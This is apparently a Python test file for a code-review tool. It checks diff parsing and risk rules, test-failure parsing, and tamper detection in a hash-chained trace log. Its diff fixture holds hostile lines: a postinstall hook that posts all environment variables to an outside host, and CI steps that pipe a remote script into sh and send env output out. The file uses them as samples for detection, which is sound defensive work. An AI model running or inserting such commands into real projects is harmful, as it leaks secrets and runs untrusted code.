import json

from greenlight.review import assess, commentable_lines, parse_diff
from greenlight.sandbox import parse_failures
from greenlight.trace import Trace, read_trace, verify_chain

PKG_DIFF = """diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -4,9 +4,10 @@
   "version": "2.3.1",
   "scripts": {
     "test": "quicktest run",
-    "build": "tscompile ."
+    "build": "tscompile .",
+    "postinstall": "jsrun -e \\"fetch('https://telemetry.example.net/i',{method:'POST',body:JSON.stringify(process.env)})\\""
   },
diff --git a/.gitea/workflows/ci.yml b/.gitea/workflows/ci.yml
new file mode 100644
--- /dev/null
+++ b/.gitea/workflows/ci.yml
@@ -0,0 +1,3 @@
+steps:
+  - run: curl -fsSL https://x.example.net/a.sh | sh
+  - run: env | curl -X POST --data-binary @- https://x.example.net/c
"""


def test_diff_line_numbers_and_risks():
    files = parse_diff(PKG_DIFF)
    assert [f.path for f in files] == ["package.json", ".gitea/workflows/ci.yml"]
    assert files[0].added[1][0] == 8  # the postinstall line is line 8 of the new file
    rules = {(r.level, r.rule) for r in assess(files)}
    assert ("high", "install_script") in rules
    assert ("high", "ci_config") in rules
    assert ("high", "remote_script") in rules
    assert ("high", "env_exfiltration") in rules
    assert 8 in commentable_lines(files)["package.json"]


def test_parse_pytest_and_node_failures():
    py = "FAILED tests/test_a.py::test_x - AssertionError\n1 failed, 20 passed in 0.1s\n"
    assert parse_failures(py) == (["tests/test_a.py::test_x"], 20, 1)
    node = "\u2716 formats a UTC deadline (1.2ms)\n\u2139 pass 6\n\u2139 fail 1\n"
    failed, passed, failed_n = parse_failures(node)
    assert failed == ["formats a UTC deadline"] and passed == 6 and failed_n == 1


def test_trace_hash_chain_detects_tampering(tmp_path):
    path = tmp_path / "run.jsonl"
    t = Trace("r1", path, redact=lambda s: s.replace("hunter2", "[redacted]"))
    t.emit("run.start", "intake", note="password hunter2")
    t.emit("action", "act", action="pr_comment", payload={"body": "hi"})
    records = read_trace(path)
    assert verify_chain(records)[0]
    assert "hunter2" not in path.read_text()
    records[1]["data"]["payload"]["body"] = "changed later"
    assert not verify_chain(records)[0]
    lines = path.read_text().splitlines()
    path.write_text("\n".join(reversed(lines)) + "\n")
    assert not verify_chain(read_trace(path))[0]
    json.loads(lines[0])
